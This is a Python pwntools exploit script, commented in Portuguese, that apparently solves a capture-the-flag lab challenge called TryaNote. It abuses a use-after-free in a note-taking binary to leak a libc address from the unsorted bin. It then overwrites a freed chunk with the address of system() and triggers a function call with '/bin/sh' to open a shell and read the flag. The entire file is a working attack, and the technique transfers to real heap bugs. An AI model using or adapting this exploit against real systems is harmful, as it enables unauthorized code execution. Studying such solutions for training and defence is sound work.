#!/usr/bin/env python3
"""Explora o use-after-free do TryaNote (TryPwnMe Two, tarefa 5).

Exemplo:
  python3 trypwnmetwo_tryanote.py 10.10.10.10 --binary ./TryaNote/tryanote

Requer pwntools e os arquivos libc.so.6/ld-2.35.so distribuídos na sala,
mantidos no mesmo diretório do executável.
"""

import argparse
from pathlib import Path

from pwn import ELF, context, log, p64, process, remote, u64


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", nargs="?", help="IP da Lab Machine")
    parser.add_argument("--port", type=int, default=5001)
    parser.add_argument("--binary", required=True, type=Path)
    parser.add_argument("--local", action="store_true", help="Testar o binário local")
    args = parser.parse_args()
    if not args.local and not args.host:
        parser.error("informe o IP da Lab Machine ou use --local")

    binary = args.binary.resolve()
    libc_path = binary.with_name("libc.so.6")
    ELF(str(binary), checksec=False)
    libc = ELF(str(libc_path), checksec=False)
    context.log_level = "info"

    tube = (
        process(str(binary), cwd=str(binary.parent))
        if args.local
        else remote(args.host, args.port, timeout=10)
    )

    def choose(choice: int) -> None:
        tube.sendlineafter(b">>", str(choice).encode())

    def create(size: int, data: bytes) -> None:
        choose(1)
        tube.sendlineafter(b"Enter entry size:", str(size).encode())
        tube.sendafter(b"Enter entry data:", data)
        tube.recvuntil(b"Entry created at index ")
        tube.recvline()

    def delete(index: int) -> None:
        choose(4)
        tube.sendlineafter(b"Enter entry index:", str(index).encode())
        tube.recvuntil(b"Entry deleted successfully")

    def read(index: int) -> bytes:
        choose(2)
        tube.sendlineafter(b"Enter entry index:", str(index).encode())
        return tube.recvuntil(b"[1] Create:", drop=True).strip(b"\n")

    def update(index: int, data: bytes) -> None:
        choose(3)
        tube.sendlineafter(b"Enter entry index:", str(index).encode())
        tube.sendafter(b"Enter data:", data)

    def call(index: int, argument: int) -> None:
        choose(5)
        tube.sendlineafter(b"Enter the index:", str(index).encode())
        tube.sendlineafter(b"Enter the data:", str(argument).encode())

    try:
        # O segundo bloco impede que o primeiro se una ao top chunk ao ser liberado.
        create(0x500, b"A" * 8)
        create(0x20, b"B" * 8)
        delete(0)

        # A entrada liberada continua acessível. O fd do unsorted bin aponta
        # para main_arena+0x60 na libc 2.35 fornecida com o desafio.
        leaked = read(0)
        if len(leaked) < 6:
            raise RuntimeError(f"vazamento inesperado: {leaked!r}")
        arena_fd = u64(leaked[:8].ljust(8, b"\0"))
        libc.address = arena_fd - libc.sym["main_arena"] - 0x60
        log.info("main_arena+0x60: %#x", arena_fd)
        log.info("base da libc: %#x", libc.address)

        # Update aceita o índice mesmo após free. Win lê o primeiro qword do
        # bloco como ponteiro de função e passa o número digitado como argumento.
        update(0, p64(libc.sym["system"]))
        binsh = next(libc.search(b"/bin/sh"))
        call(0, binsh)
        tube.sendline(b"cat flag.txt; exit")
        print(tube.recvall(timeout=5).decode(errors="replace"))
    finally:
        tube.close()


if __name__ == "__main__":
    main()
